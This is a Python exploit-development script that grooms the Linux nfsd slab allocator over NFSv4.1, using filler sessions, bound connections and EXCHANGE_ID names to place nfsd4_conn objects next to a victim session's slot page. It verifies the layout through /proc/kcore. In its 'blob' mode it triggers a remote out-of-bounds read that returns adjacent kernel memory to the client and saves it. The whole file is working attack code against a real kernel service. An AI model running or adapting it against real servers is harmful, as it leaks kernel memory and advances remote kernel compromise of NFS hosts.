#!/usr/bin/env python3
"""g64_probe -- allocator study: can page+1 of a victim slot page be a live
kmalloc-64 (nfsd4_conn / EXCHANGE_ID name) or session page?

MODE=kcsteps  create N victims (with per-victim grooms), ONE batch kcore scan,
              classify slot-page+1..+SCAN_PAGES.
MODE=blob     same + the full remote path (prime_null/discover/wire_map/arm
              0xF60, replay) for every victim; classify the blob page+1.

Knobs (env):
  TF_G64_N           victims per run                     (default 6)
  TF_G64_FILL        filler sessions (0 = skip)          (default 512)
  TF_G64_PRE_CONN    transports connected before victim  (default 0)
  TF_G64_POST_BIND   of those, BIND_CONN to victim after (default 0)
  TF_G64_PRE_SESS    extra 42-slot sessions before victim(default 0)
  TF_G64_POST_SESS   extra 42-slot sessions after victim (default 0)
  TF_G64_POST_NAMES  EXCHANGE_ID names after victim      (default 0)
  TF_G64_PRE_NAMES   EXCHANGE_ID names before victim     (default 0)
  TF_G64_HOME_BIND   conns bound to a home session before(default 0)
  TF_G64_BIND_FIRST  1: bind conns before the post names (default 0)
  TF_G64_NOSAC=1     no guard/sacrifice
"""
import json
import os
import resource
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2] if len(sys.argv) > 2 else 2049)
MODE = sys.argv[3] if len(sys.argv) > 3 else os.environ.get("TF_G64_MODE", "kcsteps")
os.environ.setdefault("TF_KC", "1")
BOOT_ID = os.environ.get("BOOT_ID", "g64%d" % int(time.time()))
JSONL = os.environ.get("TF_LIVE_JSONL", "/tmp/%s.jsonl" % BOOT_ID)
os.environ["TF_LIVE_JSONL"] = JSONL
os.environ["BOOT_ID"] = BOOT_ID
sys.argv = ["g64p", HOST, str(PORT), "probe"]

N = int(os.environ.get("TF_G64_N", "6"))
FILL = int(os.environ.get("TF_G64_FILL", "512"))
PRE_CONN = int(os.environ.get("TF_G64_PRE_CONN", "0"))
POST_BIND = int(os.environ.get("TF_G64_POST_BIND", "0"))
PRE_SESS = int(os.environ.get("TF_G64_PRE_SESS", "0"))
POST_SESS = int(os.environ.get("TF_G64_POST_SESS", "0"))
POST_NAMES = int(os.environ.get("TF_G64_POST_NAMES", "0"))
PRE_NAMES = int(os.environ.get("TF_G64_PRE_NAMES", "0"))
HOME_BIND = int(os.environ.get("TF_G64_HOME_BIND", "0"))
NOSAC = os.environ.get("TF_G64_NOSAC", "0") in ("1", "yes", "true")
SCAN_PAGES = int(os.environ.get("TF_G64_SCAN_PAGES", "2"))
BIND_FIRST = os.environ.get("TF_G64_BIND_FIRST", "0") in ("1", "yes", "true")
KEEP = os.environ.get("TF_G64_KEEP", "0") in ("1", "yes", "true")
PS_BIND = int(os.environ.get("TF_G64_PS_BIND", "0"))
POST_CONN = int(os.environ.get("TF_G64_POST_CONN", "0"))
PC_BIND = int(os.environ.get("TF_G64_PC_BIND", "0"))
PS_FIRST = os.environ.get("TF_G64_PS_FIRST", "0") in ("1", "yes", "true")

import tf2_s1_harness as H                                   # noqa: E402
Z, C2, KCX = H.Z, H.C2, H.KCX
# instrument fix: the direct map of this VM extends to PAGE_OFF+5G; the
# harness' dm_hi (PAGE_OFF+4.5G) would reject the upper half as "not canon"
try:
    KCX.dm_hi = max(hi for lo, hi, off in H.SEGS
                    if 0xffff800000000000 <= lo < 0xffffc00000000000
                    and hi - lo <= 0x800000000)
except ValueError:
    pass
SLOTS = 42
TAG_BASE = 0x4E4D0000


def q(m, o):
    return struct.unpack_from("<Q", m, o)[0]


def klass(pg):
    try:
        p = KCX.page(pg)
    except ValueError:
        return "unmapped", None
    if not p:
        return "unmapped", None
    inu, ob = p.get("inuse"), p.get("objects")
    if inu == 0 and ob == 0:
        return "free/pt", p
    known = {42: "k96", 64: "k64", 32: "k128", 21: "k192", 16: "k256",
             8: "k512", 4: "k1k", 2: "k2k", 1: "k4k", 512: "k8",
             256: "k16", 128: "k32"}
    return known.get(ob, "obj%d" % (ob,)), p


def classify(mem, tag, markers, ses_ids, kc=True):
    lo, hi = 0xFFFFFFFF80000000, 0xFFFFFFFFC0000000
    words = [q(mem, i) for i in range(0, len(mem) - 8, 8)]
    nz = sum(1 for b in mem if b)
    ntxt = sum(1 for w in words if lo <= w < hi)
    nmod = sum(1 for w in words if 0xFFFFFFFFC0000000 <= w < 0xFFFFFFFFD0000000)
    ncan = sum(1 for w in words if KCX.canon(w))
    cchunks = []
    for o in range(0, len(mem) - 0x40 + 1, 0x40):
        c = C2.is_conn(mem, o)
        if c:
            cchunks.append((o, c))
    xpt = []
    for o in range(0, len(mem) - 0x100 + 1, 0x100):
        if o + 0x1E8 > len(mem):
            break
        w = q(mem, o + 0x1E0)
        if kc and KCX.canon(w):
            try:
                raw = KCX.read(w - 0x18, 0x40)
            except (ValueError, OSError):
                continue
            c = C2.is_conn(raw, 0)
            if c:
                xpt.append((o, w, c["xp"]))
    refs = []
    if kc:
        for i, w in enumerate(words):
            if not KCX.canon(w):
                continue
            try:
                raw = KCX.read(w, 0x40)
            except (ValueError, OSError):
                continue
            c = C2.is_conn(raw, 0)
            if c:
                refs.append((i * 8, w, c["xp"], c["ses"]))
    marks = []
    for m in markers:
        b = struct.pack("<I", m & 0xFFFFFFFF)
        pos = mem.find(b)
        if 0 <= pos:
            marks.append((pos, m))
    sids = [s.hex() for s in ses_ids if mem.find(s) >= 0]
    return dict(where=tag, nz=nz, text=ntxt, mod=nmod, canon=ncan,
                n_conn_chunks=len(cchunks),
                conn_chunks=[(o, c["xp"], c["ses"], c["pers_ok"])
                             for o, c in cchunks[:8]],
                n_conn_refs=len(refs),
                conn_refs=[(o, w, xp, se) for o, w, xp, se in refs[:8]],
                marks=[(o, hex(m)) for o, m in marks[:8]], sids=sids[:2],
                n_xpt_users=len(xpt), xpt_users=[(o, w, xp) for o, w, xp in xpt[:6]],
                q0=[w for w in words[:6]])


def remote_classify(blob2, markers=()):
    mem = blob2
    cch = []
    for o in range(0, len(mem) - 0x40 + 1, 0x40):
        c = C2.is_conn(mem, o)
        if c:
            cch.append((o, c))
    marks = []
    for mk in markers:
        b = struct.pack("<I", mk & 0xFFFFFFFF)
        pos = mem.find(b)
        if 0 <= pos:
            marks.append((pos, hex(mk)))
    return dict(n_conn_chunks=len(cch), conn_offs=[o for o, _ in cch[:8]],
                marks=marks[:8])


def bind_socks(ch, socks, sid):
    made, bad = 0, 0
    for c in socks:
        try:
            st, body, _f = c.call(
                Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid + Z.p32(1)
                                 + Z.p32(0)]), label="g64bind")
            ops = Z.walk(body)[1]
        except Exception:                                # noqa: BLE001
            bad += 1
            continue
        if st == Z.E_OK and ops and not ops[0][1]:
            made += 1
            ch.socks.append(c)
        else:
            bad += 1
    return made, bad


# --------------------------------------------------------- batch session scan
def _dm_segments():
    segs = []
    for lo, hi, off in H.SEGS:
        if not (0xffff800000000000 <= lo < 0xffffc00000000000):
            continue
        if hi - lo > 0x800000000:
            continue
        segs.append((lo, hi, off))
    # sessions/slab pages were measured in the highest segment: search it first
    for lo, hi, off in sorted(segs, reverse=True):
        yield lo, hi, off


def _read_at(addr, n):
    try:
        return H.KCX.read(addr, n)
    except (ValueError, OSError):
        return None


def _is_sess(addr, sid=None):
    hdr = _read_at(addr, 0x200)
    if hdr is None:
        return None
    if sid is not None and hdr[0x38:0x48] != sid:
        return None
    sls = [q(hdr, 0xB0 + 8 * j) for j in range(SLOTS)]
    if not all(H.KCX.canon(x) for x in sls):
        return None
    if len({x & ~0xFFF for x in sls}) > 2:
        return None
    return hdr[0x38:0x48], sls


def _walk_client(first, want):
    """se_perclnt list (session+0x18) of the client that owns `first`."""
    out = {}
    cur = first
    seen = set()
    while cur not in seen and len(seen) < 4096:
        seen.add(cur)
        hdr = _read_at(cur, 0x200)
        if hdr is None:
            break
        sid = hdr[0x38:0x48]
        if sid in want and sid not in out:
            sls = [q(hdr, 0xB0 + 8 * j) for j in range(SLOTS)]
            if all(H.KCX.canon(x) for x in sls):
                out[sid] = (cur, sls)
        nxt = q(hdr, 0x18)
        if not H.KCX.canon(nxt):
            break
        cur = nxt - 0x18
    return out


def _scan_range(lo, hi, off, pref, want, out, stop_after_one=False,
                max_s=0.0, t0=0.0):
    a = lo
    step = 1 << 26
    while a < hi and len(out) < len(want):
        if max_s and time.time() - t0 > max_s:
            return
        n = min(step, hi - a)
        last = n <= 0x800
        H.KCF.seek(off + (a - lo))
        try:
            data = H.KCF.read(n)
        except OSError:
            a += max(0x100, n - 0x400)
            continue
        pos = 0
        while True:
            i = -1
            for p8 in pref:
                j = data.find(p8, pos)
                if j >= 0 and (i < 0 or j < i):
                    i = j
            if i < 0:
                break
            pos = i + 1
            if i < 0x38 or i + 16 > len(data):
                continue
            sid = want.get(data[i + 8:i + 16])
            if sid is None or sid in out:
                continue
            cand = a + i - 0x38
            r = _is_sess(cand, sid)
            if r:
                out[sid] = (cand, r[1])
                if stop_after_one:
                    return
        if last:
            break
        a += n - 0x400


def scan_sessions(sids, seed=None):
    """Find the session structs for `sids` in one pass.  First hit -> walk the
    client's se_perclnt list; full direct-map scan only as a fallback."""
    want = {}
    for s in sids:
        want[s[8:16]] = s
    pref = sorted({s[:8] for s in sids})
    out = {}
    t0 = time.time()
    # 1. walk from a seed (a session address seen in an earlier run/boot)
    if seed is not None:
        first = seed
        r = _is_sess(first)
        if r is None:
            for d in (0x1000, -0x1000, 0x2000, -0x2000):
                r = _is_sess(first + d)
                if r:
                    first += d
                    break
        if r:
            out.update(_walk_client(first, want))
    # 2. one pass: stop at the first hit, then walk the list
    if len(out) < len(want):
        for lo, hi, off in _dm_segments():
            if len(out) >= len(want):
                break
            one = {}
            _scan_range(lo, hi, off, pref, want, one, stop_after_one=True)
            if one:
                k0 = next(iter(one))
                out.update(_walk_client(one[k0][0], want))
    # 3. fallback: full scan
    if len(out) < len(want):
        for lo, hi, off in _dm_segments():
            if len(out) >= len(want):
                break
            _scan_range(lo, hi, off, pref, want, out,
                        max_s=600.0, t0=t0)
    H.log("[g64] scan: %d/%d sessions in %.1fs" %
          (len(out), len(sids), time.time() - t0))
    return out, round(time.time() - t0, 1)


def main():
    t00 = time.time()
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except (ValueError, OSError):
        pass
    p = Z.make_params(HOST, PORT, victim_slots=SLOTS, vehicle_slots=SLOTS,
                      nfsd_threads=256, temp_conn_cap=20,
                      maxresp_cached=Z.MAXRESP_CACHED, min_pairs=8,
                      discovery_marks=int(os.environ.get("TF_DISCOVER_MARKS", "48")))
    ch = H.TF2Chain(p, log=H.log, fill=FILL, sacrifice=not NOSAC, guard=not NOSAC)
    H.install_mark_cred(ch)
    ch.p0()
    if FILL:
        ch.fill96(why="g64 %s" % MODE)
    name_sock = None
    if POST_NAMES or PRE_NAMES:
        name_sock = Z.Transport(HOST, PORT, ch.stats, "g64name")
    names = []
    if HOME_BIND:
        home = ch.cn.create_session(Z.MAXRESP_CACHED, 4, "g64home")[0]
        hs = [Z.Transport(HOST, PORT, ch.stats, "g64h%02d" % i)
              for i in range(HOME_BIND)]
        rec, bad = bind_socks(ch, hs, home)
        H.log("[g64] home bind %d/%d (bad %d)" % (rec, HOME_BIND, bad))
    vic = []
    # ---------------- phase A: victims + grooms
    for k in range(N):
        pre = []
        for i in range(PRE_SESS):
            ch.cn.create_session(Z.MAXRESP_CACHED, SLOTS, "g64ps%02d" % i)
        for i in range(PRE_CONN):
            pre.append(Z.Transport(HOST, PORT, ch.stats, "g64pre%02d" % i))
        for i in range(PRE_NAMES):
            H.xid(name_sock, H.owner_name(TAG_BASE + k * 256 + i, ()),
                  label="g64pn")
            names.append(TAG_BASE + k * 256 + i)
        sid, cached, reqs = ch.new_slot_session(Z.MAXRESP_CACHED, SLOTS,
                                                "g64victim%02d" % k)
        made = bad = 0
        if BIND_FIRST:
            made, bad = bind_socks(ch, pre, sid)
        qsids = []
        for i in range(POST_SESS):
            qsids.append(ch.cn.create_session(Z.MAXRESP_CACHED, SLOTS,
                                              "g64qs%02d" % i)[0])
        if POST_CONN:
            fl = [Z.Transport(HOST, PORT, ch.stats, "g64pc%02d" % i)
                  for i in range(POST_CONN)]
            for c in fl:
                ch.socks.append(c)
            H.log("[g64] post_conn %d" % len(fl))
            if PC_BIND:
                m4, b4 = bind_socks(ch, fl[:PC_BIND], sid)
                H.log("[g64] pc_bind %d/%d to victim" % (m4, PC_BIND))
        if PS_BIND and qsids:
            tgt = qsids[0] if PS_FIRST else qsids[-1]
            m3, b3 = bind_socks(ch, pre[POST_BIND:POST_BIND + PS_BIND], tgt)
            H.log("[g64] ps_bind %d to %s" % (m3, tgt.hex()[:12]))
        for i in range(POST_NAMES):
            H.xid(name_sock, H.owner_name(TAG_BASE + k * 256 + 128 + i, ()),
                  label="g64qn")
            names.append(TAG_BASE + k * 256 + 128 + i)
        if not BIND_FIRST:
            m2, b2 = bind_socks(ch, pre, sid)
            made += m2
            bad += b2
        vic.append(dict(k=k, sid=sid, pre=pre, nconn=made, bad=bad,
                        cached=cached, reqs=reqs))
        H.log("[g64] victim %d %s conns=%d names=%d pre_sess=%d post_sess=%d" %
              (k, sid.hex()[:12], made, POST_NAMES + PRE_NAMES, PRE_SESS,
               POST_SESS))
    # ---------------- phase B: one kcore scan
    found, scan_s = ({}, None)
    if KCX.on:
        seed = int(os.environ["TF_G64_SEED"], 0) if os.environ.get("TF_G64_SEED") else None
        found, scan_s = scan_sessions([v["sid"] for v in vic], seed=seed)
    stats = []
    for v in vic:
        row = dict(k=v["k"], sid=v["sid"].hex(), nconn=v["nconn"],
                   bad=v["bad"], scan_s=scan_s, names=POST_NAMES,
                   cached=v.get("cached"), reqs=v.get("reqs"))
        ent = found.get(v["sid"])
        page = None
        if ent:
            sl, slots = ent
            row["sl"] = hex(sl)
            row["slot0_off"] = hex(slots[0] & 0xFFF)
            pages = sorted({a & ~0xFFF for a in slots})
            row["npages"] = len(pages)
            # where do the victim's conns live (se_conns @ +0x98)?
            try:
                hdr = KCX.read(sl, 0x100)
                nxt = q(hdr, 0x98)
                conns = []
                cur = nxt
                for _ in range(4):
                    raw = KCX.read(cur, 0x40)
                    c = C2.is_conn(raw, 0)
                    if not c:
                        break
                    conns.append((cur, c["xp"], c["pers_ok"]))
                    cur = q(raw, 0) - 0x00
                    if not KCX.canon(cur):
                        break
                row["conn_addr"] = [(hex(a), hex(xp), po) for a, xp, po in conns]
                row["conn_pg"] = [hex(a & ~0xFFF) for a, _, _ in conns]
                row["conn_dist"] = [((a & ~0xFFF) - pages[-1]) // 0x1000
                                    for a, _, _ in conns]
            except (ValueError, OSError):
                pass
            cls = []
            for pg in pages:
                kk, pp = klass(pg)
                d = dict(pg=hex(pg), cls=kk,
                         inuse=pp.get("inuse") if pp else None,
                         objects=pp.get("objects") if pp else None,
                         nslots=sum(1 for a in slots if (a & ~0xFFF) == pg),
                         offs=sorted((a & 0xFFF) for a in slots
                                     if (a & ~0xFFF) == pg))
                # the OOB page after THIS slot page
                try:
                    mem = KCX.read(pg + 0x1000, 0x1000)
                    kk2, pp2 = klass(pg + 0x1000)
                    cd = classify(mem, "after", names[-64:], [v["sid"]])
                    d["after_cls"] = kk2
                    d["after_inuse"] = pp2.get("inuse") if pp2 else None
                    d["after_objects"] = pp2.get("objects") if pp2 else None
                    d["after_conn_chunks"] = cd["n_conn_chunks"]
                    d["after_conn_refs"] = cd["n_conn_refs"]
                    d["after_marks"] = len(cd["marks"])
                    d["after_xpt_users"] = cd["n_xpt_users"]
                    d["after_text"] = cd["text"]
                    d["after_nz"] = cd["nz"]
                    d["after_q0"] = cd["q0"]
                except ValueError:
                    d["after_cls"] = "unmapped"
                cls.append(d)
            row["pages"] = cls
            row["p1"] = cls[-1]["after_cls"]
            row["p1_first"] = cls[0]["after_cls"]
        # ---------------- phase C: the remote blob
        if MODE == "blob" and ent:
            sl, slots = ent
            pages = sorted({a & ~0xFFF for a in slots})
            lastpg = pages[-1]
            lbase = min((a & 0xFFF) for a in slots
                        if (a & ~0xFFF) == lastpg)
            try:
                ok = ch.prime_null(v["sid"], SLOTS)
                succ = {i: None for i in range(SLOTS)}
                ch.succm[v["sid"]] = succ
                ch.pairs[v["sid"]] = []
                foundn = ch.discover(v["sid"], SLOTS, succ)
                off, _b, info = H.wire_map(ch, v["sid"], SLOTS)
                row["primed"], row["pairs"] = ok, foundn
                if off is None:
                    row["blob_why"] = str(info)[:100]
                else:
                    ch.map_offsets(v["sid"], off)
                    idx_of = {o: i for i, o in off.items()}
                    # target: a slot in the LAST slot page with the largest
                    # page offset (so the window covers most of page+1)
                    best = None
                    for (ww, tt) in sorted(succ.items()):
                        if tt is None:
                            continue
                        ao = slots[tt] & 0xFFF
                        apg = slots[tt] & ~0xFFF
                        if apg != lastpg or ao > 0xF60:
                            continue
                        if not Z.copy_fits(ao - Z.SLOT_STRIDE, Z.ARM_COPY):
                            continue
                        if best is None or ao > best[2]:
                            best = (ww, tt, ao)
                    if best is None:
                        row["blob_why"] = "no pair in the last slot page"
                    else:
                        w, t = best[0], best[1]
                        row["arm_off"] = hex(best[2])
                        ch.arm_candidate(v["sid"], w)
                        blob, full = H.replay_window(ch, v["sid"], t,
                                                     label="g64")
                        off_t = slots[t] & 0xFFF
                        blob2 = blob[0x1000 - (off_t + 0x47):]
                        try:
                            kmem = KCX.read((slots[t] & ~0xFFF) + 0x1000, 0x1000)
                        except ValueError:
                            kmem = b""
                        row["blob_eq"] = sum(1 for a, b in zip(blob2, kmem)
                                             if a == b) if kmem else 0
                        row["blob_len"] = len(blob2)
                        row["blob_remote"] = remote_classify(blob2, names[-64:])
                        with open("/tmp/g64_%s_%d.bin" % (BOOT_ID, v["k"]),
                                  "wb") as fh:
                            fh.write(blob)
            except (Z.Abort, C2.Refuse, OSError) as exc:
                row["blob_why"] = repr(exc)[:160]
        H.rec("g64_row", **row)
        stats.append(row)
        H.log("[g64] k=%d p1=%s first=%s npg=%s conn_pg=%s" %
              (v["k"], row.get("p1"), row.get("p1_first"),
               row.get("npages"), row.get("conn_dist")))
    from collections import Counter
    cnt = Counter(str(r.get("p1")) for r in stats)
    cnt_first = Counter(str(r.get("p1_first")) for r in stats)
    H.rec("g64_sum", n=len(stats), classes=dict(cnt),
          classes_first=dict(cnt_first), mode=MODE,
          cfg=dict(fill=FILL, pre_conn=PRE_CONN, post_bind=POST_BIND,
                   pre_sess=PRE_SESS, post_sess=POST_SESS,
                   post_names=POST_NAMES, pre_names=PRE_NAMES,
                   home_bind=HOME_BIND, bind_first=BIND_FIRST, nosac=NOSAC,
                   ps_bind=PS_BIND, post_conn=POST_CONN, pc_bind=PC_BIND),
          seconds=round(time.time() - t00, 1))
    print("SUMMARY", json.dumps(dict(classes=dict(cnt),
                                      classes_first=dict(cnt_first)),
                                sort_keys=True))
    if not KEEP:
        for v in vic:
            ch.drop_groom(0)
            for c in v["pre"]:
                try:
                    c.close()
                except Exception:                        # noqa: BLE001
                    pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
